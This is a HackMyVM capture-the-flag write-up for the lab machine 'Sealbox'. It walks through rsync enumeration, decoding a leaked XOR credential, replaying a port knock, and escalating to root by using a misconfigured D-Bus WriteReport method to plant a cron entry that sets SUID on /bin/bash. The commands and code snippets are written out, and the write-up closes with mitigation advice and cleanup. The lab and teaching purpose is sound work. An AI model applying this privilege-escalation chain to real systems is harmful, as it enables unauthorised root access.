---
layout: page
title: "Sealbox - HackMyVM Writeup"
subtitle: "Hidden rsync module, SMTP XOR credential, port knocking and an interface-scoped D-Bus root write"
permalink: /ctf/writeups/hackmyvm/sealbox/
platform: hackmyvm
machine_name: "Sealbox"
difficulty: Hard
os: Linux
---

## Machine Information

<div class="hmv-info-card">
  <div class="hmv-card-header">
    <div class="htb-header-left">
      <img src="{{ '/assets/images/machines/sealbox.png' | relative_url }}" alt="Sealbox" class="hmv-avatar-glow" onerror="this.onerror=null;this.src='{{ '/assets/images/logo.png' | relative_url }}';" />
      <div>
        <h3 class="hmv-machine-title">Sealbox</h3>
        <span style="font-size: 0.85rem; color: var(--text-secondary);">Linux</span>
      </div>
    </div>
    <span class="hmv-diff-badge hard">HARD</span>
  </div>

  <div class="hmv-meta-row" style="grid-template-columns: repeat(4, 1fr);">
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Platform</span>
      <span class="hmv-meta-val orange">HackMyVM</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">OS</span>
      <span class="hmv-meta-val">Linux</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">Difficulty</span>
      <span class="hmv-meta-val">Hard</span>
    </div>
    <div class="hmv-meta-col">
      <span class="hmv-meta-label">IP Address</span>
      <span class="hmv-meta-val" style="font-family: monospace; font-size: 0.95rem;">DHCP</span>
    </div>
  </div>
</div>

## Attack Path Overview

```mermaid
flowchart TD
    A["Recon: only TCP/873 rsync exposed; SSH/22 filtered"] --> B["Read captures/sync.log; decode hold destination to ir-hold/IR-2023-117"]
    B --> C["Download hidden incident pcap; parse SMTP rotation email"]
    C --> D["Hex-decode token and XOR each byte with X-Rotation-Seq 79"]
    D --> E["Replay validated TCP knock 23219,1543,8891; SSH/22 opens"]
    E --> F["SSH as backup-ops; introspect com.sysmaint.Maintenance"]
    F --> G["Interface-scoped D-Bus policy allows WriteReport; plant root cron entry"]
    G --> H["cron runs chmod +s /bin/bash; bash -p reads /root/root.txt"]
    H --> I["Remove cron entry, restore /bin/bash to 0755, verify cleanup"]
```

> [!NOTE]
> Sealbox is a Hard HackMyVM Linux machine by `mavericks`, released on
> 24 December 2026. The only externally visible service is an anonymous rsync
> daemon. Its public log leaks the encoded location of a hidden incident capture,
> and that capture contains both a rotated `backup-ops` credential and the port
> knock sequence. The foothold exposes an interface-scoped D-Bus policy that lets
> any local user call a root file-write method. The page notes that there is only
> a root flag; the user flag is defined as `<root_flag>_LOL`.

---

## Phase 1: Reconnaissance

### 1. Target and Services

The OVA was imported into VirtualBox and attached to the host-only network
`192.168.56.0/24`. WSL could not route directly to the subnet and Windows had no
Nmap installed, so full TCP discovery was performed with a pure-Python asyncio
connect scanner.

| Field | Value |
|-------|-------|
| IP address | `192.168.56.131` (DHCP) |
| MAC address | `08:00:27:48:A0:D5` |
| Hostname | `SealBoX` |
| OS | Debian GNU/Linux 13.6 (trixie) |
| Kernel | `6.12.94+deb13-amd64` x86_64 |
| SSH banner | `SSH-2.0-OpenSSH_10.0p2 Debian-7+deb13u4` |

```powershell
python tools\scan_tcp.py 192.168.56.131 -q
```

```text
host=192.168.56.131 scanned=65535 elapsed=23.14s
open=873
```

| Port | Service | Evidence |
|------|---------|----------|
| 873/tcp | rsync daemon | Anonymous module listing succeeds; `rsyncd.conf` uses `read only = yes` |
| 22/tcp | OpenSSH | Closed during baseline scan; opens for about 30 seconds after the correct port-knock sequence |
| 3306/tcp | MySQL | Local-only listener on `127.0.0.1:3306`, not reachable from the host-only interface |
| 68/udp | DHCP client | Normal host-only addressing traffic |
| 80/tcp | Apache | Not listening; `apache2.service` is in failed state |

Because this was a TCP connect scan, timeouts were treated as inconclusive, not
as proof of a filtered port. A targeted UDP probe returned no replies, so UDP
coverage is limited to the post-foothold `ss` inventory.

### 2. Anonymous rsync

The daemon exposes `captures` publicly and hides `ir-hold` from module listings:

```ini
uid = nobody
gid = nogroup
use chroot = yes
read only = yes

[captures]
    path = /srv/probe/captures
    list = yes

[ir-hold]
    path = /srv/probe/ir-hold
    list = no
```

`list = no` only removes the module from listings; it does not prevent access
when the module name is known. The public module contains several daily network
captures and a `sync.log`.

The daily captures are mostly noise. DNS queries to `telemetry.vendor-cdn.net`
decode to benign telemetry JSON with sequence numbers 0 through 13. Other daily
captures contain unrelated FTP, Telnet, and TFTP credentials and a malformed
encrypted backup-key archive; none of those leads authenticated to SSH or
provided a working key.

The useful leak is in `captures/sync.log`:

```text
2023-11-14 14:19:03 probe-sync[1337]: job=hold file=eth0_20231114_1417.pcap.gz dest=69722d686f6c642f49522d323032332d313137 status=ok
```

Hex-decoding `dest` yields:

```text
ir-hold/IR-2023-117
```

The hidden incident directory can now be fetched by name:

```bash
rsync -a rsync://192.168.56.131:873/ir-hold/IR-2023-117/ ./IR-2023-117/
gzip -dc ./IR-2023-117/eth0_20231114_1417.pcap.gz > eth0_20231114_1417.pcap
```

The compressed capture is 6,833 bytes (SHA-256
`8add69ce2f6d48d339a22c132357cafc7ecb9e24aadef9eb7fbeff9ef76810bf`); the
decompressed pcap is 10,598 bytes with 79 packets.

---

## Phase 2: Credential Recovery from the Incident Capture

The SMTP stream in the hidden pcap contains a monthly credential rotation
message:

```text
From: backup-rotate@fileserver.corp.lyon.local
To: it-admin@corp.lyon.local
Subject: [auto] Rotation mensuelle compte backup-ops
Date: Tue, 14 Nov 2023 14:17:22 +0100
X-Rotation-Seq: 79

Rotation automatique effectuee.
Compte: backup-ops
Nouveau mot de passe: <28 hex chars, redacted>
```

The value advertised as the new password is a 28-character hex string, not a
usable password. Hex-decoding it produces 14 binary bytes. `X-Rotation-Seq: 79`
is the single-byte XOR key for those bytes:

```python
token = bytes.fromhex(token_hex)         # 14 bytes
password = bytes(byte ^ 79 for byte in token)
```

The result is a 14-character printable ASCII password and authenticates as
`backup-ops` over SSH. The capture token and derived password are deliberately
redacted from this write-up and from the solver output. The solver records only
the token length and SHA-256 so the captured value can be verified without
publishing it.

Key insight: treating the hex string as the password fails; the rotation email
plus its custom header is an encoding, not ciphertext-grade protection.

---

## Phase 3: Port Knocking and SSH Foothold

The same pcap contains three different three-port SYN patterns:

| Source | SYN destination ports | Relative times (s) | Live result |
|--------|-----------------------|--------------------|-------------|
| `10.20.30.133` | `41220, 9015, 2847` | 36.88, 41.72, 43.84 | No new port |
| `10.20.30.105` | `23219, 1543, 8891` | 59.76, 62.06, 65.73 | Opens TCP/22 |
| `10.20.30.140` | `7731, 18840, 5502` | 83.02, 86.51, 90.74 | No new port |

Immediately after the middle sequence, the capture shows an SSH SYN from
`10.20.30.105:49623` to `10.20.30.20:22` at relative time 67.136 seconds. Replaying
only the `10.20.30.105` sequence against the live target opens SSH; the other two
do not.

The knock is TCP `23219 -> 1543 -> 8891` with short gaps (about 0.2 seconds):

```python
for port in (23219, 1543, 8891):
    s = socket.socket()
    s.setblocking(False)
    s.connect_ex((target, port))
    time.sleep(0.2)
```

Port 22 stays open for roughly 30 seconds. Timing matters: a full TCP scan
immediately before the knock touches the three knock ports in the wrong order,
and rapid repeated attempts can trigger a cooldown of about one minute. After a
quiet period the sequence succeeds on the first attempt. The final solver waits
65 seconds before retrying a failed knock.

With `backup-ops` password authentication enabled only for that account, the
foothold is:

```text
uid=1001(backup-ops) gid=1001(backup-ops) groupes=1001(backup-ops)
```

---

## Phase 4: Sysmaintd D-Bus Root File Write

Foothold enumeration found a root-owned custom D-Bus daemon:

```ini
[Service]
Type=simple
ExecStart=/opt/sysmaintd/sysmaintd
User=root
Restart=on-failure
```

System D-Bus introspection reveals the interface and object:

```text
com.sysmaint.Maintenance /com/sysmaint/x7f3a9c21

.Ping         method    -     s
.WriteReport  method    ss    b
```

The policy in `/etc/dbus-1/system.d/com.sysmaint.Maintenance.conf` allows any
local caller to send messages to the entire `com.sysmaint.Maintenance` interface:

```xml
<policy context="default">
  <allow send_destination="com.sysmaint.Maintenance"
         send_interface="org.freedesktop.DBus.Introspectable"/>
  <allow send_destination="com.sysmaint.Maintenance"
         send_interface="com.sysmaint.Status"/>
  <allow send_destination="com.sysmaint.Maintenance"
         send_interface="com.sysmaint.Maintenance"/>
  <allow receive_sender="com.sysmaint.Maintenance"/>
</policy>
```

The rule was intended to let callers invoke the harmless status interface
(`com.sysmaint.Status`), but because the interface `com.sysmaint.Maintenance` is
also allowed and filtering is not method-scoped, `Ping` and `WriteReport` are both
reachable by an unprivileged local user. `WriteReport(path, content)` writes the
supplied content to the supplied path as root.

The exploit plants a cron entry in a root-owned configuration directory:

```bash
dbus-send --system --print-reply \
  --dest=com.sysmaint.Maintenance \
  /com/sysmaint/x7f3a9c21 \
  com.sysmaint.Maintenance.WriteReport \
  string:"/etc/cron.d/sysmaint3" \
  string:"* * * * * root chmod +s /bin/bash\n"
```

`dbus-send` was used rather than `busctl call` because its `string:` argument
encoding preserved the cron line's trailing newline. The reply is `boolean true`,
and:

```text
644 root root 34 /etc/cron.d/sysmaint3
```

The file is root-owned, mode 644, and ends in a newline, so `cron` accepts it.
Within one minute, `/bin/bash` becomes mode `6755`. Running the SUID shell
preserves privileges with `-p`:

```text
$ bash -p -c id
uid=1001(backup-ops) gid=1001(backup-ops) euid=0(root) egid=0(root) groupes=0(root),1001(backup-ops)
```

The root flag is `/root/root.txt`:

```text
-rw-r--r-- 1 root root 33  6 oct.  2026 /root/root.txt
```

It is 33 bytes including the trailing LF.

---

## Phase 5: Verified Solver and Cleanup

`tools/solve_sealbox.py` automates the whole chain:

1. Downloads `captures/sync.log` over anonymous rsync.
2. Hex-decodes the hold destination and downloads the hidden incident module.
3. Decompresses the pcap and extracts the SMTP token and rotation sequence.
4. Derives the `backup-ops` password in memory.
5. Sends the validated knock sequence, waits for TCP/22, and authenticates over
   SSH with Paramiko.
6. Calls `com.sysmaint.Maintenance.WriteReport` through `dbus-send`.
7. Waits for cron to set SUID on `/bin/bash`, verifies `euid=0`, and reads
   `/root/root.txt`.
8. Deletes `/etc/cron.d/sysmaint3`, restores `/bin/bash` to `0755`, and verifies
   the post-cleanup identity and cron directory.

Example run:

```powershell
python tools\solve_sealbox.py --target 192.168.56.131 --output-dir loot
```

The final clean baseline run returned:

```json
{
  "status": "success",
  "cleanup_verified": true,
  "flag_redacted": true,
  "error": null
}
```

It ran from `2026-12-27T07:51:31Z` to `2026-12-27T07:52:05Z`. Cleanup
verification recorded `/bin/bash` mode `755`, `/etc/cron.d/sysmaint3` absent,
and the post-cleanup identity back to `uid=1001(backup-ops)`. The VM was powered
off with the ACPI power button after the run.

---

## Flags

| Stage | Flag | Source evidence |
|-------|------|-----------------|
| User | `0824c0e5c1ec2fde30ddfc3318e78fcf_LOL` | Required by the machine page as `<root_flag>_LOL`; derived from the root flag and accepted by HackMyVM |
| Root | `0824c0e5c1ec2fde30ddfc3318e78fcf` | `/root/root.txt`, read with `bash -p` after the root cron executed |

The root flag file is 33 bytes including the trailing LF, SHA-256
`5dc343760c4ae36f3252923a69c26e16c587d94770413c785a99dbe584b55c1e`. The derived
user flag is 36 bytes without a trailing LF (`user.txt`, SHA-256
`f08d53d966e1a96d41992b9db0f31c6b7922c9059314d14267da92abe34f9322`) and 37 bytes
with LF (`user.flag`, SHA-256
`8090d9210725560a92e187d73e34ac2f6c5fc63e1d1eff7986a0ae5ab55b71e5`).

---

## Key Takeaways & Mitigation

1. **Hidden is not protected.** `list = no` in rsync hides a module name only.
   Treat every rsync module as discoverable and require authentication and ACLs
   for sensitive data.
2. **Do not leak hidden paths in logs.** Hex-encoding a destination is an
   encoding, not access control. Keep secrets out of sync logs and restrict log
   read access.
3. **Rotation material needs encryption and secure delivery.** An XOR with a
   header value is trivial to reverse. Deliver credentials through a secrets
   manager or encrypted channel, and do not send plaintext password material over
   SMTP.
4. **Port knocking is not authentication.** The sequence is replayable by anyone
   who sees a capture. Combine it with key-based SSH and rate limiting, or use a
   proper VPN/bastion.
5. **D-Bus policies must be method- and caller-scoped.** An interface-wide
   `<allow>` granted both the intended status method and the dangerous
   `WriteReport` method. Use dedicated interfaces, per-method policy, and caller
   identity checks (or Polkit) instead of a broad default-context allow.
6. **Never expose arbitrary root file write.** Validate paths against an
   allow-list, canonicalize them, and reject writes to system directories. A
   root daemon that writes to `cron.d` turns one policy mistake into full root.
7. **Cleanup is part of the exploit.** Removing the cron file and restoring the
   SUID bit keeps the target usable and makes repeated verification honest.

---

## Sources

- `sources/remote/rsyncd.conf` - public `captures` and hidden `ir-hold` modules
- `sources/remote/sysmaintd.service` - root D-Bus daemon unit
- `sources/remote/com.sysmaint.Maintenance.conf` - interface-scoped D-Bus policy
- `sources/remote/dbus-introspection.txt` - object tree and method signatures
- `sources/remote/sshd-config-relevant.txt` - password-auth exception for `backup-ops`
- `tools/solve_sealbox.py` - end-to-end solver
- `loot/solver-run.json`, `loot/cleanup.json`, `loot/solver.log`, and
  `loot/root-proof.txt` - final solver, cleanup, and root evidence
- Companion package `HMV/Linux/Sealbox` in the writeups repository

---

*Writeup by: vulnquest58 | Date: 27 December 2026*
